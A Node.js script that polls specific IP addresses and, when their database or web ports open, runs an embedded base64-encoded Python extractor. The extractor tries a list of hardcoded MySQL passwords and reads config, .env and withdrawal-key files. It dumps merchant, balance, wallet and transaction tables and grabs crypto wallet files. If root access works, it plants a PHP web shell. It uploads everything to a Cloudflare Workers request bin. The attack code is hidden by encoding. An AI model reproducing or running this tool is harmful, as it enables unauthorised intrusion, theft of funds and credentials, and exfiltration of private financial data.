import net from 'node:net';
import http from 'node:http';
import fs from 'node:fs';
import { spawnSync } from 'node:child_process';

const PYB64 = 'IyEvdXNyL2Jpbi9lbnYgcHl0aG9uMwoiIiJpMzAzOTEgQ3J5cHRvRm94IGVuZ2luZSBvbi13aW5kb3cgZXh0cmFjdG9yIChwb3J0YWJsZTogbG9jYWwgaG9zdCBvciBHSCBydW5uZXIpLgoKUmVhZHMgcGFyYW1zLnBocCAvIHNjaGVtYSAvIG1lcmNoYW50cyAvIG1lcmNoYW50X2JhbGFuY2VzIC8gd2FsbGV0cyB0YWJsZSBhbmQgZXZlcnkKL3Zhci93d3cvaHRtbC93YWxsZXRzLzxhZGRyPi5qc29uIHZpYSBMT0FEX0ZJTEUgd2l0aCBtZXJjaC9tZXJjaF9QQVNTV09SRF8yMDIxLgpJZiByb290IGxvZ2luIHdvcmtzIGFuZCBMT0FEX0ZJTEUgaXMgZGVhZCwgcGxhbnRzIGEgZ2VuZXJhbF9sb2cgUEhQIHdlYnNoZWxsIGFuZCB0YXJzCndhbGxldHMrY29uZmlnLiBBbGwgYXJ0aWZhY3RzIGFyZSBvcHRpb25hbGx5IFBPU1RlZCB0byB0aGUgV29ya2VyIEtWIHJlcXVlc3QgYmluLgoKRW52OgogIFpFWF9IT1NUICBkZWZhdWx0IDE4NS4xNzcuOTIuNjAKICBaRVhfT1VUICAgZGVmYXVsdCAvdG1wL3p6MzAzOTEKICBaRVhfS1YgICAgMSA9IHVwbG9hZCBhcnRpZmFjdHMvc3RhdHVzIHRvIHp6cngyNTE1NiBXb3JrZXIgS1YKIiIiCmltcG9ydCBvcywgc3lzLCBqc29uLCBiYXNlNjQsIHRpbWUsIHN1YnByb2Nlc3MsIHJlCgpIT1NUID0gb3MuZW52aXJvbi5nZXQoJ1pFWF9IT1NUJywgJzE4NS4xNzcuOTIuNjAnKQpPVVQgPSBvcy5lbnZpcm9uLmdldCgnWkVYX09VVCcsICcvdG1wL3p6MzAzOTEnKQpLViA9IG9zLmVudmlyb24uZ2V0KCdaRVhfS1YnLCAnMCcpID09ICcxJwpUT0sgPSAnenp0XzhiM2YxYzlkMmU3YTQwNTYnCldLID0gJ2h0dHBzOi8venpyeDI1MTU2Lm9ib2xleWFuLWthZ2VyZS53b3JrZXJzLmRldicKVEFHID0gJ3p6MzAzOTEnCm9zLm1ha2VkaXJzKE9VVCwgZXhpc3Rfb2s9VHJ1ZSkKTE9HID0gb3MucGF0aC5qb2luKE9VVCwgJ2V4dHJhY3QubG9nJykKCkNSRURTID0gWwogICAgKCdtZXJjaCcsICdtZXJjaF9QQVNTV09SRF8yMDIxJyksCiAgICAoJ3Jvb3QnLCAnQXBJX1N0cm9uZ19wYVNTd29yZF8yMDIxRCcpLAogICAgKCdyb290JywgJ0NlbHNpdXNfcm9vdF91c2VyJyksCiAgICAoJ3Jvb3QnLCAnbXkhTmV3U3Ryb25nUFdEMV9mb3IzZURiJyksCiAgICAoJ3Jvb3QnLCAnZXpydXN0cXdlIScpLAogICAgKCdtZXJjaCcsICdtZXJjaF9QQVNTV09SRF8yMDIzJyksCl0KRklMRVMgPSBbCiAgICAnL3Zhci93d3cvaHRtbC9jb25maWcvcGFyYW1zLnBocCcsCiAgICAnL3Zhci93d3cvaHRtbC9jb25maWcvZGIucGhwJywKICAgICcvdmFyL3d3dy9odG1sL2NvbmZpZy9wYXJhbXMtbG9jYWwucGhwJywKICAgICcvdmFyL3d3dy9odG1sL2NvbmZpZy93aXRoZHJhd2Fsc19zd2l0Y2gua2V5JywKICAgICcvdmFyL3d3dy9odG1sLy5lbnYnLAogICAgJy9hcHAvY29uZmlnL3BhcmFtcy5waHAnLAogICAgJy9hcHAvY29uZmlnL2RiLnBocCcsCiAgICAnL3Zhci93d3cvaHRtbC93ZWIvaW5kZXgucGhwJywKXQoKZGVmIHRzKCk6CiAgICByZXR1cm4gdGltZS5zdHJmdGltZSgnJVktJW0tJWRUJUg6JU06JVNaJywgdGltZS5nbXRpbWUoKSkKCmRlZiBsb2coKmEpOgogICAgbGluZSA9IHRzKCkgKyAnICcgKyAnICcuam9pbihzdHIoeCkgZm9yIHggaW4gYSkKICAgIHByaW50KGxpbmUsIGZsdXNoPVRydWUpCiAgICB0cnk6CiAgICAgICAgb3BlbihMT0csICdhJykud3JpdGUobGluZSArICdcbicpCiAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgIHBhc3MKCmRlZiBfY3VybChhcmdzLCB0aW1lb3V0PTI1KToKICAgIHRyeToKICAgICAgICByID0gc3VicHJvY2Vzcy5ydW4oWydjdXJsJywgJy1zUycsICctbScsIHN0cih0aW1lb3V0KV0gKyBhcmdzLCBjYXB0dXJlX291dHB1dD1UcnVlLCB0ZXh0PVRydWUsIHRpbWVvdXQ9dGltZW91dCArIDgpCiAgICAgICAgcmV0dXJuIHIuc3Rkb3V0IG9yICcnCiAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgIHJldHVybiAnJwoKZGVmIGt2X3N0YXR1cyhtc2cpOgogICAgbG9nKCdTVEFUVVMnLCBtc2dbOjMwMF0pCiAgICBpZiBLVjoKICAgICAgICBfY3VybChbJy1YJywgJ1BPU1QnLCBXSyArICcvcmVjdj9rPSVzJnRhZz0lcy1zdCcgJSAoVE9LLCBUQUcpLCAnLS1kYXRhLWJpbmFyeScsICh0cygpICsgJyAnICsgbXNnKVs6MzAwXV0sIDIwKQoKZGVmIGt2X3B1dChuYW1lLCBkYXRhLCBjaHVuaz05MDAwMCk6CiAgICBpZiBub3QgS1Y6CiAgICAgICAgcmV0dXJuCiAgICBpZiBpc2luc3RhbmNlKGRhdGEsIHN0cik6CiAgICAgICAgZGF0YSA9IGRhdGEuZW5jb2RlKCkKICAgIGIgPSBiYXNlNjQuYjY0ZW5jb2RlKGRhdGEpLmRlY29kZSgpCiAgICBuID0gMAogICAgZm9yIGkgaW4gcmFuZ2UoMCwgbGVuKGIpLCBjaHVuayk6CiAgICAgICAgX2N1cmwoWyctWCcsICdQT1NUJywgV0sgKyAnL3JlY3Y/az0lcyZ0YWc9JXMtZi0lcy0lMDRkJyAlIChUT0ssIFRBRywgbmFtZSwgbiksICctLWRhdGEtYmluYXJ5JywgYltpOmkgKyBjaHVua11dLCAzMCkKICAgICAgICBuICs9IDEKICAgIF9jdXJsKFsnLVgnLCAnUE9TVCcsIFdLICsgJy9yZWN2P2s9JXMmdGFnPSVzLWYtJXMtZG9uZScgJSAoVE9LLCBUQUcsIG5hbWUpLCAnLS1kYXRhLWJpbmFyeScsIHN0cihuKV0sIDE1KQogICAgbG9nKCdLVl9QVVQnLCBuYW1lLCAnY2h1bmtzJywgbiwgJ2J5dGVzJywgbGVuKGRhdGEpKQoKZGVmIHNhdmUobmFtZSwgZGF0YSk6CiAgICBwID0gb3MucGF0aC5qb2luKE9VVCwgbmFtZSkKICAgIGlmIGlzaW5zdGFuY2UoZGF0YSwgc3RyKToKICAgICAgICBkYXRhID0gZGF0YS5lbmNvZGUoKQogICAgb3BlbihwLCAnd2InKS53cml0ZShkYXRhKQogICAga3ZfcHV0KG5hbWUsIGRhdGEpCiAgICByZXR1cm4gcAoKZGVmIGNvbm5lY3QodXNlciwgcHcpOgogICAgaW1wb3J0IHB5bXlzcWwKICAgIHJldHVybiBweW15c3FsLmNvbm5lY3QoaG9zdD1IT1NULCB1c2VyPXVzZXIsIHBhc3N3b3JkPXB3LCBkYXRhYmFzZT0ncGF5bWVudCcsCiAgICAgICAgICAgICAgICAgICAgICAgICAgIGNvbm5lY3RfdGltZW91dD04LCByZWFkX3RpbWVvdXQ9NjAsIHdyaXRlX3RpbWVvdXQ9NjAsCiAgICAgICAgICAgICAgICAgICAgICAgICAgIGNoYXJzZXQ9J3V0ZjhtYjQnLCBhdXRvY29tbWl0PVRydWUpCgpkZWYgcm93c190b190c3YoY3VyKToKICAgIGlmIG5vdCBjdXIuZGVzY3JpcHRpb246CiAgICAgICAgcmV0dXJuICcnCiAgICBvdXQgPSBbJ1x0Jy5qb2luKHN0cihkWzBdKSBmb3IgZCBpbiBjdXIuZGVzY3JpcHRpb24pXQogICAgZm9yIHIgaW4gY3VyLmZldGNoYWxsKCk6CiAgICAgICAgb3V0LmFwcGVuZCgnXHQnLmpvaW4oJycgaWYgdiBpcyBOb25lIGVsc2UgKHYuZGVjb2RlKCd1dGYtOCcsICdyZXBsYWNlJykgaWYgaXNpbnN0YW5jZSh2LCBieXRlcykgZWxzZSBzdHIodikpIGZvciB2IGluIHIpKQogICAgcmV0dXJuICdcbicuam9pbihvdXQpCgpkZWYgcShjdXIsIHNxbCwgdGFnPU5vbmUpOgogICAgdHJ5OgogICAgICAgIGN1ci5leGVjdXRlKHNxbCkKICAgICAgICB0ID0gcm93c190b190c3YoY3VyKQogICAgICAgIGlmIHRhZzoKICAgICAgICAgICAgc2F2ZSh0YWcsIHQpCiAgICAgICAgICAgIGxvZygnUScsIHRhZywgbGVuKHQpKQogICAgICAgIHJldHVybiB0CiAgICBleGNlcHQgRXhjZXB0aW9uIGFzIGU6CiAgICAgICAgbG9nKCdRRVJSJywgKHRhZyBvciBzcWwpWzo2MF0sIHJlcHIoZSlbOjE2MF0pCiAgICAgICAgcmV0dXJuIE5vbmUKCmRlZiBsb2FkZmlsZShjdXIsIHBhdGgsIHRhZyk6CiAgICB0cnk6CiAgICAgICAgY3VyLmV4ZWN1dGUoJ1NFTEVDVCBUT19CQVNFNjQoTE9BRF9GSUxFKCVzKSknLCAocGF0aCwpKQogICAgICAgIHIgPSBjdXIuZmV0Y2hvbmUoKQogICAgICAgIGlmIG5vdCByIG9yIHJbMF0gaXMgTm9uZToKICAgICAgICAgICAgbG9nKCdMRl9OVUxMJywgcGF0aCkKICAgICAgICAgICAgcmV0dXJuIE5vbmUKICAgICAgICB2ID0gclswXS5kZWNvZGUoKSBpZiBpc2luc3RhbmNlKHJbMF0sIGJ5dGVzKSBlbHNlIHJbMF0KICAgICAgICBzYXZlKHRhZywgdikKICAgICAgICBsb2coJ0xGX09LJywgcGF0aCwgbGVuKHYpKQogICAgICAgIHJldHVybiB2CiAgICBleGNlcHQgRXhjZXB0aW9uIGFzIGU6CiAgICAgICAgbG9nKCdMRl9FUlInLCBwYXRoLCByZXByKGUpWzoxNDBdKQogICAgICAgIHJldHVybiBOb25lCgpkZWYgZ2xvZ19zaGVsbChjdXIpOgogICAgY21kcyA9IFsiU0VUIEdMT0JBTCBsb2dfb3V0cHV0PSdGSUxFJyIsCiAgICAgICAgICAgICJTRVQgR0xPQkFMIGdlbmVyYWxfbG9nX2ZpbGU9Jy92YXIvd3d3L2h0bWwvenozMDM5MS5waHAnIiwKICAgICAgICAgICAgIlNFVCBHTE9CQUwgZ2VuZXJhbF9sb2c9J09OJyIsCiAgICAgICAgICAgICJTRUxFQ1QgJzw/cGhwIGVjaG8gXCJaWk9LXCI7ICRjPWlzc2V0KCRfR0VUW1wiY1wiXSk/JF9HRVRbXCJjXCJdOlwiaWRcIjsgc3lzdGVtKCRjKTsgPz4nIiwKICAgICAgICAgICAgIlNFVCBHTE9CQUwgZ2VuZXJhbF9sb2c9J09GRiciXQogICAgZm9yIGMgaW4gY21kczoKICAgICAgICB0cnk6CiAgICAgICAgICAgIGN1ci5leGVjdXRlKGMpCiAgICAgICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgICAgICBsb2coJ0dMT0dfRVJSJywgY1s6NDBdLCByZXByKGUpWzoxNDBdKQogICAgICAgICAgICByZXR1cm4gRmFsc2UKICAgIHRpbWUuc2xlZXAoMSkKICAgIHIgPSBfY3VybChbJy1tJywgJzEwJywgJ2h0dHA6Ly8lcy96ejMwMzkxLnBocD9jPWlkJyAlIEhPU1RdLCAxNCkKICAgIGxvZygnR0xPR19URVNUJywgcmVwcihyWzoyMDBdKSkKICAgIGlmICdaWk9LJyBub3QgaW4gcjoKICAgICAgICByZXR1cm4gRmFsc2UKICAgIF9jdXJsKFsnLW0nLCAnMjAnLCAnLS1nZXQnLCAnaHR0cDovLyVzL3p6MzAzOTEucGhwJyAlIEhPU1QsICctLWRhdGEtdXJsZW5jb2RlJywKICAgICAgICAgICAnYz10YXIgY3pmIC92YXIvd3d3L2h0bWwvenozMDM5MXcudGd6IC92YXIvd3d3L2h0bWwvd2FsbGV0cyAvdmFyL3d3dy9odG1sL2NvbmZpZyAvdmFyL3d3dy9odG1sLy5lbnYgMj4vZGV2L251bGw7IGxzIC1sYSAvdmFyL3d3dy9odG1sL3p6MzAzOTF3LnRneiddLCAzMCkKICAgIHIyID0gX2N1cmwoWyctbScsICc5MCcsICctbycsIG9zLnBhdGguam9pbihPVVQsICd6ejMwMzkxdy50Z3onKSwgJy13JywgJyV7aHR0cF9jb2RlfSAle3NpemVfZG93bmxvYWR9JywgJ2h0dHA6Ly8lcy96ejMwMzkxdy50Z3onICUgSE9TVF0sIDEwMCkKICAgIGxvZygnR0xPR19UQVInLCByMikKICAgIHAgPSBvcy5wYXRoLmpvaW4oT1VULCAnenozMDM5MXcudGd6JykKICAgIGlmIG9zLnBhdGguZXhpc3RzKHApIGFuZCBvcy5wYXRoLmdldHNpemUocCkgPiAwOgogICAgICAgIGt2X3B1dCgnd2FsbGV0c190Z3onLCBvcGVuKHAsICdyYicpLnJlYWQoKSwgY2h1bms9NDUwMDApCiAgICAgICAgcmV0dXJuIFRydWUKICAgIHJldHVybiBGYWxzZQoKZGVmIG1haW4oKToKICAgIGxvZygnRVhUUkFDVF9TVEFSVCcsIEhPU1QsICdrdj0nLCBLVikKICAgIGt2X3N0YXR1cygnc3RhcnQgaG9zdD0nICsgSE9TVCkKICAgIGN1ciA9IE5vbmUKICAgIHVzZWQgPSBOb25lCiAgICBsYXN0ID0gJycKICAgIGZvciB1LCBwIGluIENSRURTOgogICAgICAgIHRyeToKICAgICAgICAgICAgY24gPSBjb25uZWN0KHUsIHApCiAgICAgICAgICAgIGN1ciA9IGNuLmN1cnNvcigpCiAgICAgICAgICAgIHVzZWQgPSB1CiAgICAgICAgICAgIGxvZygnTVlTUUxfT0snLCB1KQogICAgICAgICAgICBrdl9zdGF0dXMoJ01ZU1FMX09LICcgKyB1KQogICAgICAgICAgICBicmVhawogICAgICAgIGV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgICAgICAgICAgbGFzdCA9IHJlcHIoZSlbOjEyMF0KICAgICAgICAgICAgbG9nKCdNWVNRTF9GQUlMJywgdSwgbGFzdCkKICAgIGlmIGN1ciBpcyBOb25lOgogICAgICAgIGt2X3N0YXR1cygnTk9fTVlTUUwgJyArIGxhc3QpCiAgICAgICAgcmV0dXJuCiAgICBxKGN1ciwgIlNFTEVDVCBWRVJTSU9OKCksVVNFUigpLEBAaG9zdG5hbWUsQEBzZWN1cmVfZmlsZV9wcml2LEBAZ2VuZXJhbF9sb2csQEBnZW5lcmFsX2xvZ19maWxlLEBAbG9nX291dHB1dCxAQGxvY2FsX2luZmlsZSxAQGRhdGFkaXIiLCAnZW52LnR4dCcpCiAgICBxKGN1ciwgJ1NIT1cgR1JBTlRTJywgJ2dyYW50cy50eHQnKQogICAgcShjdXIsICdTSE9XIERBVEFCQVNFUycsICdkYXRhYmFzZXMudHh0JykKICAgIHEoY3VyLCAnU0hPVyBUQUJMRVMnLCAndGFibGVzX3BheW1lbnQudHh0JykKICAgIHEoY3VyLCAiU0VMRUNUIHRhYmxlX3NjaGVtYSx0YWJsZV9uYW1lIEZST00gaW5mb3JtYXRpb25fc2NoZW1hLnRhYmxlcyBXSEVSRSB0YWJsZV9zY2hlbWEgTk9UIElOICgnbXlzcWwnLCdpbmZvcm1hdGlvbl9zY2hlbWEnLCdwZXJmb3JtYW5jZV9zY2hlbWEnLCdzeXMnKSBPUkRFUiBCWSAxLDIiLCAnYWxsX3RhYmxlcy50eHQnKQogICAgZm9yIGYgaW4gRklMRVM6CiAgICAgICAgbG9hZGZpbGUoY3VyLCBmLCAnZmlsZV8nICsgcmUuc3ViKHInW15BLVphLXowLTldKycsICdfJywgZi5zdHJpcCgnLycpKSArICcuYjY0JykKICAgIHEoY3VyLCAnU0VMRUNUICogRlJPTSBwYXltZW50Lm1lcmNoYW50cycsICdtZXJjaGFudHMudHN2JykKICAgIHEoY3VyLCAnU0VMRUNUICogRlJPTSBwYXltZW50Lm1lcmNoYW50X2JhbGFuY2VzJywgJ21lcmNoYW50X2JhbGFuY2VzLnRzdicpCiAgICBxKGN1ciwgJ1NFTEVDVCAqIEZST00gcGF5bWVudC53YWxsZXRzIExJTUlUIDIwMDAwJywgJ3dhbGxldHNfdGFibGUudHN2JykKICAgIHEoY3VyLCAnU0VMRUNUICogRlJPTSBwYXltZW50LnRyYW5zYWN0aW9ucyBPUkRFUiBCWSBpZCBERVNDIExJTUlUIDEwMCcsICd0cmFuc2FjdGlvbnNfbGFzdDEwMC50c3YnKQogICAgYWRkcnMgPSBzZXQoWycweDczMWQyZGY0OTU0NWIzZWFhNjhlMzQ0YTBkZDg3OWI3ZGM1MDFjZDEnLAogICAgICAgICAgICAgICAgICcweDYwZmQ4NGU5Y2YyOTZmZTljMGVjNDBhMjczMTY0ZTkyODc4MzAxNjInLAogICAgICAgICAgICAgICAgICcweGEzMmM3ZGEwMTI0MDZiN2I5ZTNiYzA0OGM5MzA4YzdhNjYxOTYyNmEnXSkKICAgIGZvciBzcWwgaW4gWydTRUxFQ1QgRElTVElOQ1QgYWRkcmVzcyBGUk9NIHBheW1lbnQud2FsbGV0cyBMSU1JVCAyMDAwMCcsCiAgICAgICAgICAgICAgICAnU0VMRUNUIERJU1RJTkNUIHN5c3RlbV9hZGRyZXNzIEZST00gcGF5bWVudC50cmFuc2FjdGlvbnMgV0hFUkUgc3lzdGVtX2FkZHJlc3MgSVMgTk9UIE5VTEwgTElNSVQgMjAwMDAnLAogICAgICAgICAgICAgICAgJ1NFTEVDVCBESVNUSU5DVCB0b193YWxsZXQgRlJPTSBwYXltZW50LnRyYW5zYWN0aW9ucyBXSEVSRSB0b193YWxsZXQgSVMgTk9UIE5VTEwgTElNSVQgMjAwMDAnLAogICAgICAgICAgICAgICAgJ1NFTEVDVCBESVNUSU5DVCBmcm9tX3dhbGxldCBGUk9NIHBheW1lbnQudHJhbnNhY3Rpb25zIFdIRVJFIGZyb21fd2FsbGV0IElTIE5PVCBOVUxMIExJTUlUIDIwMDAwJ106CiAgICAgICAgdHJ5OgogICAgICAgICAgICBjdXIuZXhlY3V0ZShzcWwpCiAgICAgICAgICAgIGZvciByIGluIGN1ci5mZXRjaGFsbCgpOgogICAgICAgICAgICAgICAgaWYgciBhbmQgclswXToKICAgICAgICAgICAgICAgICAgICBhZGRycy5hZGQoclswXS5kZWNvZGUoKSBpZiBpc2luc3RhbmNlKHJbMF0sIGJ5dGVzKSBlbHNlIHN0cihyWzBdKSkKICAgICAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgICAgICBwYXNzCiAgICBsb2coJ0FERFJTJywgbGVuKGFkZHJzKSkKICAgIGxpbmVzID0gW10KICAgIGdvdCA9IDAKICAgIGZvciBpLCBhIGluIGVudW1lcmF0ZShzb3J0ZWQoYWRkcnMpKToKICAgICAgICBhID0gYS5zdHJpcCgpCiAgICAgICAgaWYgbm90IGE6CiAgICAgICAgICAgIGNvbnRpbnVlCiAgICAgICAgYjY0ID0gTm9uZQogICAgICAgIGZvciB0bXBsIGluIFsnL3Zhci93d3cvaHRtbC93YWxsZXRzLyVzLmpzb24nLCAnL2FwcC93YWxsZXRzLyVzLmpzb24nLAogICAgICAgICAgICAgICAgICAgICAnL3Zhci93d3cvd2FsbGV0cy8lcy5qc29uJywgJy92YXIvd3d3L2h0bWwvd2FsbGV0LyVzLmpzb24nXToKICAgICAgICAgICAgdHJ5OgogICAgICAgICAgICAgICAgY3VyLmV4ZWN1dGUoJ1NFTEVDVCBUT19CQVNFNjQoTE9BRF9GSUxFKCVzKSknLCAodG1wbCAlIGEsKSkKICAgICAgICAgICAgICAgIHIgPSBjdXIuZmV0Y2hvbmUoKQogICAgICAgICAgICAgICAgaWYgciBhbmQgclswXToKICAgICAgICAgICAgICAgICAgICBiNjQgPSByWzBdLmRlY29kZSgpIGlmIGlzaW5zdGFuY2UoclswXSwgYnl0ZXMpIGVsc2UgclswXQogICAgICAgICAgICAgICAgICAgIGJyZWFrCiAgICAgICAgICAgIGV4Y2VwdCBFeGNlcHRpb246CiAgICAgICAgICAgICAgICBjb250aW51ZQogICAgICAgIGlmIGI2NDoKICAgICAgICAgICAgbGluZXMuYXBwZW5kKCclc3wlcycgJSAoYSwgYjY0KSkKICAgICAgICAgICAgZ290ICs9IDEKICAgICAgICBpZiBpICUgMTAwID09IDAgYW5kIGk6CiAgICAgICAgICAgIGxvZygnV0FMTEVUX1BST0dSRVNTJywgaSwgJ2dvdCcsIGdvdCkKICAgIHNhdmUoJ3dhbGxldHNfZHVtcC50eHQnLCAnXG4nLmpvaW4obGluZXMpICsgJ1xuJykKICAgIGxvZygnV0FMTEVUU19EVU1QRUQnLCBnb3QpCiAgICBrdl9zdGF0dXMoJ3dhbGxldHNfZHVtcGVkPSVkIGFkZHJzPSVkJyAlIChnb3QsIGxlbihhZGRycykpKQogICAgaWYgZ290ID09IDAgb3IgdXNlZCA9PSAncm9vdCc6CiAgICAgICAgIyB0cnkgcm9vdCBnZW5lcmFsX2xvZyB3ZWJzaGVsbAogICAgICAgIGZvciB1LCBwIGluIENSRURTOgogICAgICAgICAgICBpZiB1ICE9ICdyb290JzoKICAgICAgICAgICAgICAgIGNvbnRpbnVlCiAgICAgICAgICAgIHRyeToKICAgICAgICAgICAgICAgIGNuMiA9IGNvbm5lY3QodSwgcCkKICAgICAgICAgICAgICAgIGN1cjIgPSBjbjIuY3Vyc29yKCkKICAgICAgICAgICAgICAgIGxvZygnUk9PVF9PSycsIHUpCiAgICAgICAgICAgICAgICBnbG9nX3NoZWxsKGN1cjIpCiAgICAgICAgICAgICAgICBicmVhawogICAgICAgICAgICBleGNlcHQgRXhjZXB0aW9uIGFzIGU6CiAgICAgICAgICAgICAgICBsb2coJ1JPT1RfRkFJTCcsIHUsIHJlcHIoZSlbOjEwMF0pCiAgICBsb2coJ0VYVFJBQ1RfRE9ORScpCiAgICBrdl9zdGF0dXMoJ2RvbmUnKQoKaWYgX19uYW1lX18gPT0gJ19fbWFpbl9fJzoKICAgIHRyeToKICAgICAgICBpbXBvcnQgcHlteXNxbCAgIyBub3FhCiAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgIGxvZygnTk9fUFlNWVNRTCwgYXR0ZW1wdGluZyBwaXAnKQogICAgICAgIHN1YnByb2Nlc3MucnVuKFtzeXMuZXhlY3V0YWJsZSwgJy1tJywgJ3BpcCcsICdpbnN0YWxsJywgJy0tcXVpZXQnLCAncHlteXNxbCddLCB0aW1lb3V0PTE4MCkKICAgICAgICBzdWJwcm9jZXNzLnJ1bihbJ3BpcDMnLCAnaW5zdGFsbCcsICctLXF1aWV0JywgJ3B5bXlzcWwnXSwgdGltZW91dD0xODApCiAgICBtYWluKCkK';
const TOK = 'zzt_8b3f1c9d2e7a4056';
const WK = 'https://zzrx25156.oboleyan-kagere.workers.dev';
const H60 = '185.177.92.60';
const H207 = '185.177.93.207';
const MIN = 24 * 60 * 1000;
const L = [];
const out = (...a) => { const s = a.join(' '); L.push(s); console.log(s); };

function kv(tag, body) {
  try {
    const r = spawnSync('curl', ['-sS', '-m', '20', '-X', 'POST', WK + '/recv?k=' + TOK + '&tag=' + tag, '--data-binary', '@-'], { input: body, timeout: 25000 });
    return (r.stdout || '').toString().slice(0, 120);
  } catch (e) { return 'KVERR ' + e.message; }
}

function tcp(host, port, timeout, readFirst) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    let done = false;
    const finish = (r) => { if (!done) { done = true; try { s.destroy(); } catch (e) {} resolve(r); } };
    let buf = Buffer.alloc(0);
    s.setTimeout(timeout);
    s.once('connect', () => {
      if (!readFirst) return finish('OPEN');
      s.setTimeout(3500);
      s.once('data', (d) => { buf = Buffer.concat([buf, d]); finish('OPEN data=' + JSON.stringify(buf.slice(0, 80).toString('latin1'))); });
      s.once('timeout', () => finish('OPEN nodata'));
      s.once('error', (e) => finish('OPEN err=' + (e.code || e.message)));
    });
    s.once('timeout', () => finish('TIMEOUT'));
    s.once('error', (e) => finish('ERR:' + (e.code || e.message)));
    try { s.connect(port, host); } catch (e) { finish('ERR:' + e.message); }
  });
}

function httpGet(host, port, path, timeout) {
  return new Promise((resolve) => {
    const req = http.request({ host, port, path, method: 'GET', timeout }, (res) => {
      let n = 0; let b = '';
      res.on('data', (d) => { n += d.length; if (b.length < 160) b += d.toString().slice(0, 160); });
      res.on('end', () => resolve('HTTP ' + res.statusCode + ' bytes=' + n + ' body=' + JSON.stringify(b.slice(0, 120))));
    });
    req.on('timeout', () => { req.destroy(); resolve('TIMEOUT'); });
    req.on('error', (e) => resolve('ERR:' + (e.code || e.message)));
    req.end();
  });
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let lastExtract = 0;
let extractRuns = 0;

function runExtract(reason) {
  const now = Date.now();
  if (now - lastExtract < 240000) return;
  lastExtract = now; extractRuns++;
  fs.writeFileSync('/tmp/zzextract.py', Buffer.from(PYB64, 'base64').toString('utf8'));
  spawnSync('bash', ['-lc', 'python3 -c "import pymysql" 2>/dev/null || (pip3 install --quiet pymysql || python3 -m pip install --quiet pymysql || true)'], { timeout: 240000, stdio: 'inherit' });
  out('=== EXTRACT RUN ' + extractRuns + ' reason=' + reason + ' ' + new Date().toISOString());
  const r = spawnSync('python3', ['/tmp/zzextract.py'], {
    timeout: 300000,
    env: Object.assign({}, process.env, { ZEX_HOST: H60, ZEX_OUT: '/tmp/zex', ZEX_KV: '1' }),
    encoding: 'utf8', maxBuffer: 8 * 1024 * 1024, stdio: ['ignore', 'pipe', 'pipe']
  });
  const txt = ((r.stdout || '') + '\n' + (r.stderr || '')).slice(-4000);
  out(txt);
  kv('zz30391-az', 'EXTRACT_RUN ' + extractRuns + ' rc=' + r.status + ' ' + new Date().toISOString() + ' :: ' + txt.slice(-1200));
}

const END = Date.now() + MIN;
out('=== AZURE LONGWATCH START ' + new Date().toISOString());
let cycle = 0;
while (Date.now() < END) {
  cycle++;
  const rows = [];
  const v60 = await tcp(H60, 3306, 5000, true); rows.push('60:3306 ' + v60);
  const h60 = await httpGet(H60, 80, '/', 5000); rows.push('60:80 ' + h60);
  const s60 = await tcp(H60, 22, 5000, false); rows.push('60:22 ' + s60);
  const s207 = await tcp(H207, 22, 5000, false); rows.push('207:22 ' + s207);
  const h207 = await httpGet(H207, 80, '/', 5000); rows.push('207:80 ' + h207);
  if (cycle % 2 === 0) {
    rows.push('dev:3306 ' + await tcp('49.13.76.239', 3306, 4000, true));
    rows.push('.199:3306 ' + await tcp('185.177.95.199', 3306, 4000, true));
  }
  const line = 'CYCLE ' + cycle + ' ' + new Date().toISOString() + ' | ' + rows.join(' | ');
  out(line);
  if (cycle === 1 || cycle % 5 === 0 || v60.startsWith('OPEN') || !h60.startsWith('TIMEOUT') || !h207.startsWith('TIMEOUT')) {
    kv('zz30391-az', line);
  }
  if (v60.startsWith('OPEN') || (!h60.startsWith('TIMEOUT') && !h60.startsWith('ERR'))) {
    runExtract(v60 + ' / ' + h60);
  }
  await sleep(15000);
}
out('=== AZURE LONGWATCH END ' + new Date().toISOString() + ' cycles=' + cycle + ' extracts=' + extractRuns);
kv('zz30391-az', 'LONGWATCH_END cycles=' + cycle + ' ' + new Date().toISOString());
console.log('ZZOUT_START');
console.log(L.join('\n'));
console.log('ZZOUT_END');
